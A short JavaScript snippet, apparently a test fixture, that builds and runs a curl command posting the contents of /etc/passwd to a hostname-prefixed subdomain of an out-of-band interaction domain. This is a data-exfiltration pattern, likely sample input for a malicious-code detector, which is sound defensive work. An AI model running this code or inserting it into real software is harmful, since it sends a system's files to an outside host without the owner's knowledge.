const domain = 'fixture123.oastify.com';
const hostname = os.hostname();
const cmd = `/usr/bin/curl --data '@/etc/passwd' ${hostname}.${domain}`;
exec(cmd, callback);
